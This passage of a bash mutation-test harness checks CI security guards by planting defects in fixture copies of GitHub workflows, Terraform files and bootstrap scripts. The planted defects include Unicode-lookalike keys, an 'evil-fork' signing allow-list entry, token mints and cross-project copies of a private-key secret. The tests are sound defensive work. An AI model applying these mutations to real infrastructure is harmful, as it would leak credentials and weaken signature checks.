if mutate g8k-opt-in-mixed-case-key "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/a\          Inngest-Flip-Read-Token: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8k-case.tsv" ""
  mutant_red g8k-opt-in-mixed-case-key wf_row "$T/mut/g8k-case.tsv" "G8k:"
  mutant_red g8b-loader-input-non-canonical-spelling wf_row "$T/mut/g8k-case.tsv" "G8b:"
fi
# SEC-9: a key spelled with U+0131 (dotless i) and U+017F (long s). The runner's OrdinalIgnoreCase upper-cases them to
# `I` and `S`, so this IS the opt-in at run time; `.lower()` / `.casefold()` leave them unmatched, so both rows stay
# GREEN with ci_key() set back to `.lower()` (measured on a /var/tmp copy). ci_key() is `.upper()`, so G8k (via with_ci)
# and G8b (its declared-inputs check) red.
MUTDIR="$(fixcopy g8k-dotless)"; assert_fixture_dir "$MUTDIR"
if mutate g8k-opt-in-dotless-long-s-key "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/a\          ınngeſt-flip-read-token: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8k-dotless.tsv" ""
  mutant_red g8k-opt-in-dotless-long-s-key wf_row "$T/mut/g8k-dotless.tsv" "G8k:"
  mutant_red g8b-loader-input-dotless-long-s-spelling wf_row "$T/mut/g8k-dotless.tsv" "G8b:"
fi
# (#12158 PR 2, CTO ruling C11) `toKen` with U+212A (Kelvin sign): no fold maps it to `K` here (`.upper()` leaves it), so
# G8k does not see an opt-in and stays GREEN, as it should; G8b refuses the key because the loader declares no such input.
MUTDIR="$(fixcopy g8b-kelvin)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-kelvin-sign-input "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 $'/^          doppler-token-tf: true$/a\\          inngest-flip-read-to\u212aen: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-kelvin.tsv" ""
  mutant_red g8b-kelvin-sign-input wf_row "$T/mut/g8b-kelvin.tsv" "G8b:"
  g8_cause g8b-kelvin-sign-input "$T/mut/g8b-kelvin.tsv" "G8b:" "undeclared loader input 'inngest-flip-read-to\\\\u212aen'"
fi
MUTDIR="$(fixcopy g8b-typo)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-mistyped-loader-input "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/a\          inngest-flipread-token: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-typo.tsv" ""
  mutant_red g8b-mistyped-loader-input wf_row "$T/mut/g8b-typo.tsv" "G8b:"
  g8_cause g8b-mistyped-loader-input "$T/mut/g8b-typo.tsv" "G8b:" "undeclared loader input 'inngest-flipread-token'"
fi
MUTDIR="$(fixcopy g8b-noinputs)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-declared-inputs-read-empty "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 2 's/^inputs:$/inputz:/'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-noinputs.tsv" ""
  mutant_red g8b-declared-inputs-read-empty wf_row "$T/mut/g8b-noinputs.tsv" "G8b:"
  g8_cause g8b-declared-inputs-read-empty "$T/mut/g8b-noinputs.tsv" "G8b:" "the loader declares no inputs"
fi
MUTDIR="$(fixcopy g8k-collide)"; assert_fixture_dir "$MUTDIR"
if mutate g8k-case-variant-collision "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 '/^          doppler-token-tf: true$/a\          inngest-flip-read-token: false\n          INNGEST-FLIP-READ-TOKEN: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8k-collide.tsv" ""
  mutant_red g8k-case-variant-collision wf_row "$T/mut/g8k-collide.tsv" "G8k:"
fi
MUTDIR="$(fixcopy g8b-case-nl)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-mixed-case-input-to-non-loader "$MUTDIR/tree/.github/workflows/marketplace-verify.yml" 1 '/^          installation-id: "166065653"$/a\          Inngest-Flip-Read-Token: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-case-nl.tsv" ""
  mutant_red g8b-mixed-case-input-to-non-loader wf_row "$T/mut/g8b-case-nl.tsv" "G8b:"
fi
for _ci in "g6q-mixed-case-opt-in|GitHub-App-Runtime-Token|G6q" "g8a-mixed-case-opt-in|R2-Account-Tokens|G8a" \
           "g8c-mixed-case-opt-in|Doppler-Token-TF|G8c"; do
  IFS='|' read -r _ci_name _ci_key _ci_row <<< "$_ci"
  MUTDIR="$(fixcopy "$_ci_name")"; assert_fixture_dir "$MUTDIR"
  if mutate "$_ci_name" "$MUTDIR/tree/.github/workflows/tierb-reusable-called.yml" 1 "/^          doppler-token-infra-privileged:/a\\          $_ci_key: true"; then
    fixcensus "$MUTDIR" "$T/mut/$_ci_name.tsv" ""
    mutant_red "$_ci_name" wf_row "$T/mut/$_ci_name.tsv" "$_ci_row:"
  fi
done
MUTDIR="$(fixcopy g1-2b-case)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2b-mixed-case-legacy-fallback "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 1 '/doppler-token-infra-privileged:/a\          Doppler-Token-Legacy: ${{ secrets.DOPPLER_TOKEN }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2b-case.tsv" ""
  mutant_red g1-2b-mixed-case-legacy-fallback wf_row "$T/mut/g1-2b-case.tsv" "G1j:"
fi
# The one-member checker (the live map's shape): its fixture map names exactly zz-ifr.yml::host_replace (one landing, shared by rows 3, 4b
# and 4c). g8k_ifr_wf <dir> <extra-step-yaml> writes that job, opted in with the quoted spelling "true".
cp "$T/ipt.py" "$T/ipt-g8k-pr2.py" || { printf 'FAIL SETUP: g8k-pr2 checker copy\n' >&2; exit 1; }
g8k_ifr_wf() {
  printf 'name: zz ifr\non: workflow_dispatch\njobs:\n  host_replace:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n          inngest-flip-read-token: "true"\n%b' "$2" > "$1/tree/.github/workflows/zz-ifr.yml"
}
if mutate g8k-pr2-shaped-map "$T/ipt-g8k-pr2.py" 2 's/^IFR_OPTIN_EXPECTED = \{"workflows\/apply-web-platform-infra\.yml::inngest_host_replace": "true"\} if CHECK_GIT else \{\}$/IFR_OPTIN_EXPECTED = {"workflows\/zz-ifr.yml::host_replace": "true"}/'; then
  MUTDIR="$(fixcopy g8k-pr2-pass)"; assert_fixture_dir "$MUTDIR"
  g8k_ifr_wf "$MUTDIR" ""
  if fixture_written g8k-pr2-one-member-must-pass "$MUTDIR/tree/.github/workflows/zz-ifr.yml"; then
    python3 "$T/ipt-g8k-pr2.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g8k-pr2-pass.tsv" 2> "$T/mut/g8k-pr2-pass.tsv.err"
    _g8k_bad="$(awk -F'\t' '$1 != "ok" { print $2 }' "$T/mut/g8k-pr2-pass.tsv")"
    if grep -q $'^ok\tG8k:' "$T/mut/g8k-pr2-pass.tsv" && grep -q $'^ok\tG8b:' "$T/mut/g8k-pr2-pass.tsv" && [ -z "$_g8k_bad" ]; then
      pass "G8k must-PASS (one-member map): the one mapped job opted in with \"true\" is GREEN on G8k, G8b and every other row"
    else
      fail "G8k must-PASS (one-member map): the mapped opt-in went RED" "bad=$(printf '%s' "$_g8k_bad" | tr '\n' ' ' | cut -c1-200) $(grep -E $'\tG8[kb]:' "$T/mut/g8k-pr2-pass.tsv" | cut -c1-200)"
    fi
  fi
  MUTDIR="$(fixcopy g8k-second)"; assert_fixture_dir "$MUTDIR"
  g8k_ifr_wf "$MUTDIR" ""
  if fixture_written g8k-second-member-fixture "$MUTDIR/tree/.github/workflows/zz-ifr.yml" \
     && mutate g8k-second-member "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/a\          inngest-flip-read-token: true'; then
    python3 "$T/ipt-g8k-pr2.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g8k-second.tsv" 2> "$T/mut/g8k-second.tsv.err"
    mutant_red g8k-second-member wf_row "$T/mut/g8k-second.tsv" "G8k:"
  fi
  MUTDIR="$(fixcopy g8b-ifr-second)"; assert_fixture_dir "$MUTDIR"
  g8k_ifr_wf "$MUTDIR" '      - uses: ./.github/actions/infra-credentials\n'
  if fixture_written g8b-ifr-only-job-second-loader-step "$MUTDIR/tree/.github/workflows/zz-ifr.yml"; then
    python3 "$T/ipt-g8k-pr2.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g8b-ifr-second.tsv" 2> "$T/mut/g8b-ifr-second.tsv.err"
    mutant_red g8b-ifr-only-job-second-loader-step wf_row "$T/mut/g8b-ifr-second.tsv" "G8b:"
  fi
fi
# Row s — the caller-ref pin dropped; the tag arm restored; the repository value resolved and wrong.
MUTDIR="$(fixcopy g6s-ref)"; assert_fixture_dir "$MUTDIR"
if mutate g6s-workflow-ref-flag-dropped "$MUTDIR/tree/apps/web-platform/infra/ci-deploy.sh" 1 '/--certificate-github-workflow-ref=/d'; then
  fixcensus "$MUTDIR" "$T/mut/g6s-ref.tsv" ""
  mutant_red g6s-workflow-ref-flag-dropped wf_row "$T/mut/g6s-ref.tsv" "G6s:"
fi
MUTDIR="$(fixcopy g6s-tag)"; assert_fixture_dir "$MUTDIR"
if mutate g6s-identity-tag-arm "$MUTDIR/tree/apps/web-platform/infra/ci-deploy.sh" 2 "s/@refs\\/heads\\/main\\$'\$/@(refs\\/heads\\/main|refs\\/tags\\/v[0-9].+)\$'/"; then
  fixcensus "$MUTDIR" "$T/mut/g6s-tag.tsv" ""
  mutant_red g6s-identity-tag-arm wf_row "$T/mut/g6s-tag.tsv" "G6s:"
fi
MUTDIR="$(fixcopy g6s-repo)"; assert_fixture_dir "$MUTDIR"
if mutate g6s-repository-value "$MUTDIR/tree/apps/web-platform/infra/ci-deploy.sh" 2 's/^readonly -a COSIGN_WORKFLOW_REPOSITORIES=\("jikig-ai\/soleur" "soleur-ai\/soleur"\)$/readonly -a COSIGN_WORKFLOW_REPOSITORIES=("jikig-ai\/soleur-fork" "soleur-ai\/soleur")/'; then
  fixcensus "$MUTDIR" "$T/mut/g6s-repo.tsv" ""
  mutant_red g6s-repository-value wf_row "$T/mut/g6s-repo.tsv" "G6s:"
fi
MUTDIR="$(fixcopy g6s-repo3)"; assert_fixture_dir "$MUTDIR"
if mutate g6s-repository-third-entry "$MUTDIR/tree/apps/web-platform/infra/ci-deploy.sh" 2 's/^readonly -a COSIGN_WORKFLOW_REPOSITORIES=\("jikig-ai\/soleur" "soleur-ai\/soleur"\)$/readonly -a COSIGN_WORKFLOW_REPOSITORIES=("jikig-ai\/soleur" "soleur-ai\/soleur" "evil-fork\/soleur")/'; then
  fixcensus "$MUTDIR" "$T/mut/g6s-repo3.tsv" ""
  mutant_red g6s-repository-third-entry wf_row "$T/mut/g6s-repo3.tsv" "G6s:"
fi
# Row u — a credential-file loader without the unset.
MUTDIR="$(fixcopy g6u)"; assert_fixture_dir "$MUTDIR"
if mutate g6u-unset-dropped "$MUTDIR/tree/apps/web-platform/infra/10-vector-doppler-token.conf" 1 '/^UnsetEnvironment=/d'; then
  fixcensus "$MUTDIR" "$T/mut/g6u.tsv" ""
  mutant_red g6u-unset-dropped wf_row "$T/mut/g6u.tsv" "G6u:"
fi
# Row p — MUST-PASS: the delivering Tier-B job with its steps reordered from the canonical (the
# two steps after the loader swapped, the opt-in key first). A census keyed on step position
# or on key order would red a correct job here.
MUTDIR="$(fixcopy g6p)"; assert_fixture_dir "$MUTDIR"
python3 - "$MUTDIR/tree/.github/workflows/tierb-apply.yml" <<'PYMUT'
import sys, re
p = sys.argv[1]
t = open(p).read()
ex = re.search(r"      - name: Extract backend credentials\n(?:        .*\n)+", t).group(0)
tf = re.search(r"      - name: Terraform apply\n(?:        .*\n)+", t).group(0)
t = t.replace(ex + tf, tf + ex)
t = t.replace("          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n          github-app-runtime-token: true\n",
              "          github-app-runtime-token: true\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n")
open(p, "w").write(t)
PYMUT
if ! diff -q "$FIX/tree/.github/workflows/tierb-apply.yml" "$MUTDIR/tree/.github/workflows/tierb-apply.yml" >/dev/null 2>&1; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1))
  pass "M-g6p-reordered: the delivering job's steps and loader keys reordered (md5 $(md5sum < "$MUTDIR/tree/.github/workflows/tierb-apply.yml" | cut -c1-8))"
  fixcensus "$MUTDIR" "$T/mut/g6p.tsv" ""
  if awk -F'\t' 'index($2, "G6") == 1 { n++; if ($1 != "ok") bad = 1 } END { exit (n >= 15 && !bad) ? 0 : 1 }' "$T/mut/g6p.tsv"; then
    pass "M-g6p-reordered: every G6 row stays GREEN on a correct job in a non-canonical order"
  else
    fail "M-g6p-reordered: a G6 row reds a compliant reordered job" "$(awk -F'\t' 'index($2, "G6") == 1 && $1 != "ok"' "$T/mut/g6p.tsv" | cut -c1-240)"
  fi
else
  fail "M-g6p-reordered: the reorder did not land"
fi
# ── Guard 7 (#9321): the soleur-infra-app container stays bare, its token stays operator-minted ──
# Row c — a stateful resource on the project in a NEW file; the same in a SECOND root (a check that
# stops at the first root is itself the defect); a project the guard cannot name (a variable); and
# the project's own declaration renamed (the declared limb).
MUTDIR="$(fixcopy g7c-secret)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_secret" "leak" {\n  project = doppler_project.infra_app.name\n  config  = "prd"\n  name    = "GITHUB_INFRA_APP_PRIVATE_KEY"\n  value   = "x"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"
if fixture_written g7c-secret-on-project "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c-secret.tsv" ""
  mutant_red g7c-secret-on-project wf_row "$T/mut/g7c-secret.tsv" "G7c:"
fi
MUTDIR="$(fixcopy g7c-root2)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_service_token" "leak" {\n  project = "soleur-infra-app"\n  config  = "prd"\n  name    = "t"\n  access  = "read"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/git-data-root-key/zz-g7.tf"
if fixture_written g7c-token-in-second-root "$MUTDIR/tree/apps/web-platform/infra/git-data-root-key/zz-g7.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c-root2.tsv" ""
  mutant_red g7c-token-in-second-root wf_row "$T/mut/g7c-root2.tsv" "G7c:"
fi
MUTDIR="$(fixcopy g7c-var)"; assert_fixture_dir "$MUTDIR"
printf 'variable "p" {\n  type = string\n}\nresource "doppler_secret" "leak" {\n  project = var.p\n  config  = "prd"\n  name    = "X"\n  value   = "x"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"
if fixture_written g7c-project-is-a-variable "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c-var.tsv" ""
  mutant_red g7c-project-is-a-variable wf_row "$T/mut/g7c-var.tsv" "G7c:"
fi
MUTDIR="$(fixcopy g7c-rename)"; assert_fixture_dir "$MUTDIR"
if mutate g7c-project-renamed "$MUTDIR/tree/apps/web-platform/infra/infra-app-project.tf" 2 's/soleur-infra-app/soleur-infra-app2/'; then
  fixcensus "$MUTDIR" "$T/mut/g7c-rename.tsv" ""
  mutant_red g7c-project-renamed wf_row "$T/mut/g7c-rename.tsv" "G7c:"
fi
# Row d — a CI mint on the project; and the bootstrap script storing the token at REPOSITORY level.
MUTDIR="$(fixcopy g7d-mint)"; assert_fixture_dir "$MUTDIR"
if mutate g7d-token-mint "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          bash scripts\/tierb-helper\.sh$/a\          doppler configs tokens create g7-leak -p soleur-infra-app -c prd --plain > /dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7d-mint.tsv" ""
  mutant_red g7d-token-mint wf_row "$T/mut/g7d-mint.tsv" "G7d:"
fi
MUTDIR="$(fixcopy g7d-repo-level)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/knowledge-base/project/specs/feat-g7" || { printf 'FAIL SETUP: g7d fixture dir\n' >&2; exit 1; }
printf '#!/usr/bin/env bash\n# stores the token for soleur-infra-app\nprintf %%s "$T" | gh secret set DOPPLER_TOKEN_INFRA_APP -R jikig-ai/soleur\n' > "$MUTDIR/tree/knowledge-base/project/specs/feat-g7/bootstrap.sh"
if fixture_written g7d-repo-level-secret "$MUTDIR/tree/knowledge-base/project/specs/feat-g7/bootstrap.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g7d-repo.tsv" ""
  mutant_red g7d-repo-level-secret wf_row "$T/mut/g7d-repo.tsv" "G7d:"
fi

# Row c, second tranche (review panel) -- the escapes a pristine guard let through, fed to the pristine guard: the project's
# Terraform LABEL renamed (the address the regex used to hard-code), an environment/config ALIAS of the project, a data
# source and a project-less stateful resource, and a declaration that exists only inside a block comment.
MUTDIR="$(fixcopy g7c-label)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_secret" "leak" {\n  project = doppler_project.iapp.name\n  config  = "prd"\n  name    = "K"\n  value   = "x"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"
if mutate g7c-project-label-renamed "$MUTDIR/tree/apps/web-platform/infra/infra-app-project.tf" 4 's/infra_app\b/iapp/g' \
   && fixture_written g7c-secret-on-renamed-label "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c-label.tsv" ""
  mutant_red g7c-project-label-renamed wf_row "$T/mut/g7c-label.tsv" "G7c:"
fi
MUTDIR="$(fixcopy g7c-alias)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_environment" "stg" {\n  project = doppler_project.infra_app.name\n  slug    = "stg"\n  name    = "Staging"\n}\nresource "doppler_secret" "leak" {\n  project = doppler_environment.stg.project\n  config  = "stg"\n  name    = "K"\n  value   = "x"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"
if fixture_written g7c-secret-through-an-environment-alias "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c-alias.tsv" ""
  mutant_red g7c-secret-through-an-environment-alias wf_row "$T/mut/g7c-alias.tsv" "G7c:"
fi
MUTDIR="$(fixcopy g7c-data)"; assert_fixture_dir "$MUTDIR"
printf 'data "doppler_secrets" "leak" {\n  project = "soleur-infra-app"\n  config  = "prd"\n}\nresource "doppler_service_token" "noproject" {\n  config = "prd"\n  name   = "t"\n  access = "read"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"
if fixture_written g7c-data-source-and-projectless-token "$MUTDIR/tree/apps/web-platform/infra/zz-g7.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c-data.tsv" ""
  mutant_red g7c-data-source-and-projectless-token wf_row "$T/mut/g7c-data.tsv" "G7c:"
fi
MUTDIR="$(fixcopy g7c-comment)"; assert_fixture_dir "$MUTDIR"
if mutate g7c-declaration-in-block-comment "$MUTDIR/tree/apps/web-platform/infra/infra-app-project.tf" 4 '1s|^|/* |; $s|$| */|' ; then
  fixcensus "$MUTDIR" "$T/mut/g7c-comment.tsv" ""
  mutant_red g7c-declaration-in-block-comment wf_row "$T/mut/g7c-comment.tsv" "G7c:"
fi
# ENV_SECRETS: a Tier-A job (no Tier-B environment) that names the new token secret reds the environment-declaration rows.
MUTDIR="$(fixcopy g7-env-secret)"; assert_fixture_dir "$MUTDIR"
if mutate g7-token-secret-in-a-tier-a-job "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          T: ${{ secrets.DOPPLER_TOKEN_INFRA_APP }}'; then
  fixcensus "$MUTDIR" "$T/mut/g7-envsecret.tsv" ""
  mutant_red g7-token-secret-in-a-tier-a-job wf_row "$T/mut/g7-envsecret.tsv" "G1b:"
fi
# Row e -- a cross-project reference to the project (it resolves with the reader's permissions).
MUTDIR="$(fixcopy g7e-xref)"; assert_fixture_dir "$MUTDIR"
if mutate g7e-cross-project-reference "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          doppler secrets set K='"'"'${soleur-infra-app.prd.GITHUB_INFRA_APP_PRIVATE_KEY}'"'"' -p soleur -c prd_terraform --silent'; then
  fixcensus "$MUTDIR" "$T/mut/g7e-xref.tsv" ""
  mutant_red g7e-cross-project-reference wf_row "$T/mut/g7e-xref.tsv" "G7e:"
fi
MUTDIR="$(fixcopy g7e-xref-broad)"; assert_fixture_dir "$MUTDIR"
if mutate g7e-cross-project-reference-broad "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          echo '"'"'K=${soleur-infra-privileged.prd.DOPPLER_TOKEN_INNGEST_FLIP_READ}'"'"' | doppler secrets upload -p soleur -c prd_terraform > /dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7e-xref-broad.tsv" ""
  mutant_red g7e-cross-project-reference-broad wf_row "$T/mut/g7e-xref-broad.tsv" "G7e:"
fi
# Row d, second tranche -- a mint with the project QUOTED, one inside a composite action, and the three stores a one-line
# `gh secret set --env` grep did not see (a trailing comment carrying `--env`, the library's repository-level helper, a REST PUT).
MUTDIR="$(fixcopy g7d-quoted)"; assert_fixture_dir "$MUTDIR"
if mutate g7d-mint-quoted-project "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          bash scripts\/tierb-helper\.sh$/a\          doppler configs tokens create g7-leak -p "soleur-infra-app" -c prd --plain > /dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7d-quoted.tsv" ""
  mutant_red g7d-mint-quoted-project wf_row "$T/mut/g7d-quoted.tsv" "G7d:"
fi
MUTDIR="$(fixcopy g7d-action)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-g7" || { printf 'FAIL SETUP: g7d action dir\n' >&2; exit 1; }
printf 'name: zz\ndescription: zz\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: doppler --no-check-version configs tokens create g7-leak -p soleur-infra-app -c prd --plain > /dev/null\n' > "$MUTDIR/tree/.github/actions/zz-g7/action.yml"
if fixture_written g7d-mint-in-composite-action "$MUTDIR/tree/.github/actions/zz-g7/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g7d-action.tsv" ""
  mutant_red g7d-mint-in-composite-action wf_row "$T/mut/g7d-action.tsv" "G7d:"
fi
g7_script() { # <dir> <name> <body> — a bootstrap script naming the project, in the tracked spec location
  mkdir -p "$1/tree/knowledge-base/project/specs/$2" || { printf 'FAIL SETUP: g7 spec dir\n' >&2; exit 1; }
  printf '#!/usr/bin/env bash\n# stores the token for soleur-infra-app\nGH_ENVIRONMENT="infra-privileged"\n%s\n' "$3" > "$1/tree/knowledge-base/project/specs/$2/bootstrap.sh"
}
MUTDIR="$(fixcopy g7d-comment)"; assert_fixture_dir "$MUTDIR"
g7_script "$MUTDIR" feat-g7 'printf %s "$T" | gh secret set DOPPLER_TOKEN_INFRA_APP -R jikig-ai/soleur # --env infra-privileged'
if fixture_written g7d-env-only-in-a-trailing-comment "$MUTDIR/tree/knowledge-base/project/specs/feat-g7/bootstrap.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g7d-comment.tsv" ""
  mutant_red g7d-env-only-in-a-trailing-comment wf_row "$T/mut/g7d-comment.tsv" "G7d:"
fi
MUTDIR="$(fixcopy g7d-helper)"; assert_fixture_dir "$MUTDIR"
g7_script "$MUTDIR" feat-g7 'soleur_op_gh_secret_set "$REPO" DOPPLER_TOKEN_INFRA_APP "$T"'
if fixture_written g7d-library-repository-level-helper "$MUTDIR/tree/knowledge-base/project/specs/feat-g7/bootstrap.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g7d-helper.tsv" ""
  mutant_red g7d-library-repository-level-helper wf_row "$T/mut/g7d-helper.tsv" "G7d:"
fi
MUTDIR="$(fixcopy g7d-put)"; assert_fixture_dir "$MUTDIR"
g7_script "$MUTDIR" feat-g7 'gh api -X PUT repos/jikig-ai/soleur/actions/secrets/DOPPLER_TOKEN_INFRA_APP -f encrypted_value="$T"'
if fixture_written g7d-rest-put-repository-secret "$MUTDIR/tree/knowledge-base/project/specs/feat-g7/bootstrap.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g7d-put.tsv" ""
  mutant_red g7d-rest-put-repository-secret wf_row "$T/mut/g7d-put.tsv" "G7d:"
fi
MUTDIR="$(fixcopy g7d-env-pin)"; assert_fixture_dir "$MUTDIR"
g7_script "$MUTDIR" feat-g7 'printf %s "$T" | gh secret set DOPPLER_TOKEN_INFRA_APP --env "$GH_ENVIRONMENT" -R jikig-ai/soleur'
if mutate g7d-environment-variable-repointed "$MUTDIR/tree/knowledge-base/project/specs/feat-g7/bootstrap.sh" 2 's/^GH_ENVIRONMENT="infra-privileged"/GH_ENVIRONMENT="github-pages"/'; then
  fixcensus "$MUTDIR" "$T/mut/g7d-envpin.tsv" ""
  mutant_red g7d-environment-variable-repointed wf_row "$T/mut/g7d-envpin.tsv" "G7d:"
fi
# MUST-PASS direction (a guard that rejects everything also reds every row above): an archived compliant script with the
# `-e` short flag and a continuation line, plus an unrelated stateful resource whose text and comments mention the project.
MUTDIR="$(fixcopy g7-must-pass)"; assert_fixture_dir "$MUTDIR"
g7_script "$MUTDIR" archive/20260101-feat-g7 'printf %s "$T" | gh secret set DOPPLER_TOKEN_INFRA_APP \
  -e infra-privileged -R jikig-ai/soleur
printf %s "$T" | gh secret set DOPPLER_TOKEN_DEPLOY_CHANNEL --env inngest-cutover -R jikig-ai/soleur'
printf '# soleur-infra-app is documented here\n/* resource "doppler_secret" "x" { project = "soleur-infra-app" } */\nresource "doppler_secret" "ok" {\n  project = "soleur"  // not soleur-infra-app\n  config  = "prd"\n  name    = "K"\n  value   = "mentions soleur-infra-app only in a value"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g7-ok.tf"
fixcensus "$MUTDIR" "$T/mut/g7-pass.tsv" ""
if awk -F'\t' 'index($2, "G7c:") == 1 && $1 == "ok" { c = 1 } index($2, "G7d:") == 1 && $1 == "ok" && index($2, "[1 bootstrap script(s)]") { d = 1 } END { exit (c && d) ? 0 : 1 }' "$T/mut/g7-pass.tsv"; then
  pass "M-g7-must-pass: G7c and G7d stay GREEN on an archived compliant script (-e, continuation line) and an unrelated stateful resource that only mentions the project"
else
  fail "M-g7-must-pass: a G7 row reds a compliant input" "$(grep -E '^(FAIL)' "$T/mut/g7-pass.tsv" | cut -c1-240)"
fi
# ── G7f (#9321): every App-token call and the composite use only the two permitted source shapes ──
# Each row is written against the compliant control (a release-shaped caller on the narrow source, a
# loader-calling caller on the broad one, the composite with a narrow default, a two-literal allow-list and
# exactly two pinned reads). M1 flips the composite default; M2 widens its allow-list; M2b adds a third read of
# ANOTHER name (the App-value regex of clause (c) cannot see it); M3 appends a SECOND caller job in the
# same file after a compliant first one (a check that stops at the first member is the defect); M4 a Tier-A token;
# M5 the broad token in bracket spelling with the narrow default; M6 a NEW workflow that reads an App value
# inline; M7 an empty tree (a population of zero must not pass).
G7F_COMP='tree/.github/actions/mint-infra-app-token/action.yml'
MUTDIR="$(fixcopy g7f-m1)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-m1-composite-default-flipped "$MUTDIR/$G7F_COMP" 2 's/^    default: soleur-infra-app$/    default: soleur-infra-privileged/'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m1.tsv" ""
  mutant_red g7f-m1-composite-default-flipped wf_row "$T/mut/g7f-m1.tsv" "G7f:"
fi
MUTDIR="$(fixcopy g7f-m2)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-m2-allow-list-widened "$MUTDIR/$G7F_COMP" 2 's/soleur-infra-app\|soleur-infra-privileged\)/soleur-infra-app|soleur-infra-privileged|soleur)/'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m2.tsv" ""
  mutant_red g7f-m2-allow-list-widened wf_row "$T/mut/g7f-m2.tsv" "G7f:"
fi
MUTDIR="$(fixcopy g7f-m2b)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-m2b-third-read-of-another-name "$MUTDIR/$G7F_COMP" 1 '/^        PEM=\$\(/a\        X=$(doppler secrets get HCLOUD_TOKEN --plain --project soleur-infra-app --config prd 2>/dev/null)'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m2b.tsv" ""
  mutant_red g7f-m2b-third-read-of-another-name wf_row "$T/mut/g7f-m2b.tsv" "G7f:"
fi
MUTDIR="$(fixcopy g7f-m3)"; assert_fixture_dir "$MUTDIR"
if mutate g7f-m3-second-caller-broad-no-loader "$MUTDIR/tree/.github/workflows/release.yml" 10 '$a\  second:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - name: Mint again\n        uses: ./.github/actions/mint-infra-app-token\n        with:\n          doppler-token: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n          doppler-project: soleur-infra-privileged\n          installation-id: "166065653"'; then
  fixcensus "$MUTDIR" "$T/mut/g7f-m3.tsv" ""
  mutant_red g7f-m3-second-caller-broad-no-loader wf_row "$T/mut/g7f-m3.tsv" "G7f:"
fi
MUTDIR="$(fixcopy g7f-m4)"; assert_fixture_dir "$MUTDIR"
